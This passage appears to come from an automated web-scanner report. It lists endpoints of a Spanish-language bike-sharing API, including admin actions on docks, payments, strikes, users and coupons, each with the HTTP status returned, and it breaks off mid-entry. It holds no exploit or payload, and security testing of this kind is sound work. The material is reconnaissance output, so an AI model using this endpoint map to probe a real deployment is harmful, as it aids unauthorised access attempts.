* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv/
  * Node Name: `http://frontend/api/reportes/area/csv/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial/
  * Node Name: `http://frontend/api/reportes/comercial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota/
  * Node Name: `http://frontend/api/reportes/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion/
  * Node Name: `http://frontend/api/reportes/operacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen
  * Node Name: `http://frontend/api/reportes/resumen`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen/
  * Node Name: `http://frontend/api/reportes/resumen/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte/
  * Node Name: `http://frontend/api/reportes/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios/
  * Node Name: `http://frontend/api/reportes/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte
  * Node Name: `http://frontend/api/soporte`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/
  * Node Name: `http://frontend/api/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/3075071024943503059
  * Node Name: `http://frontend/api/soporte/3075071024943503059`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets
  * Node Name: `http://frontend/api/soporte/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/
  * Node Name: `http://frontend/api/soporte/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10
  * Node Name: `http://frontend/api/soporte/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/3213993908016792162
  * Node Name: `http://frontend/api/soporte/tickets/10/3213993908016792162`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/5844311461569011925
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/5844311461569011925`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/1126166601503866466
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/1126166601503866466`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/4646374589447200201
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/4646374589447200201`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/2652182403316247776
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/2652182403316247776`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/5906907814513835213
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/5906907814513835213`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/2997948969363923504
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/2997948969363923504`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario/
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/5536687271273560931
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/5536687271273560931`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/7463917835632560533
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/7463917835632560533`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/513504631215881983
  * Node Name: `http://frontend/api/soporte/tickets/513504631215881983`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/
  * Node Name: `http://frontend/api/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/9182843718231150072
  * Node Name: `http://frontend/api/strikes/9182843718231150072`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario
  * Node Name: `http://frontend/api/strikes/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/
  * Node Name: `http://frontend/api/strikes/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10
  * Node Name: `http://frontend/api/strikes/usuario/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10/
  * Node Name: `http://frontend/api/strikes/usuario/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/1915294187114479658
  * Node Name: `http://frontend/api/strikes/usuario/1915294187114479658`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/
  * Node Name: `http://frontend/api/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/814989690130496484
  * Node Name: `http://frontend/api/suscripciones/814989690130496484`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/tickets%3F=
  * Node Name: `http://frontend/api/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/
  * Node Name: `http://frontend/api/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10
  * Node Name: `http://frontend/api/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/
  * Node Name: `http://frontend/api/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/1826732615080856692
  * Node Name: `http://frontend/api/tickets/10/1826732615080856692`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/2454640746601059621
  * Node Name: `http://frontend/api/tickets/2454640746601059621`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos/
  * Node Name: `http://frontend/api/tickets/abiertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados/
  * Node Name: `http://frontend/api/tickets/asignados/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/
  * Node Name: `http://frontend/api/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/6881035247140981693
  * Node Name: `http://frontend/api/usuarios/10/6881035247140981693`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo
  * Node Name: `http://frontend/api/usuarios/10/bloqueo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/883759847140050041
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/883759847140050041`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/3789224379810662579
  * Node Name: `http://frontend/api/usuarios/3789224379810662579`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/viajes/
  * Node Name: `http://frontend/api/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/7261454652619267434
  * Node Name: `http://frontend/api/viajes/7261454652619267434`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual
  * Node Name: `http://frontend/api/viajes/actual`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual/
  * Node Name: `http://frontend/api/viajes/actual/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/estadisticas/
  * Node Name: `http://frontend/api/viajes/estadisticas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio/
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar
  * Node Name: `http://frontend/api/anclajes/10/habilitar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/anclajes/10/habilitar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado/
  * Node Name: `http://frontend/api/bicicletas/10/estado/ ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida
  * Node Name: `http://frontend/api/notificaciones/10/leida`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida/
  * Node Name: `http://frontend/api/notificaciones/10/leida/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver
  * Node Name: `http://frontend/api/tickets/10/resolver`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver/
  * Node Name: `http://frontend/api/tickets/10/resolver/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar
  * Node Name: `http://frontend/api/tickets/10/tomar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar/
  * Node Name: `http://frontend/api/tickets/10/tomar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba
  * Node Name: `http://frontend/api/usuarios/10/prueba ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba/
  * Node Name: `http://frontend/api/usuarios/10/prueba/ ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar/ ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar/ ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/ ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar
  * Node Name: `http://frontend/api/admin/cupones/10/activar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar/
  * Node Name: `http://frontend/api/admin/cupones/10/activar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar
  * Node Name: `http://frontend/api/admin/cupones/10/desactivar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar/
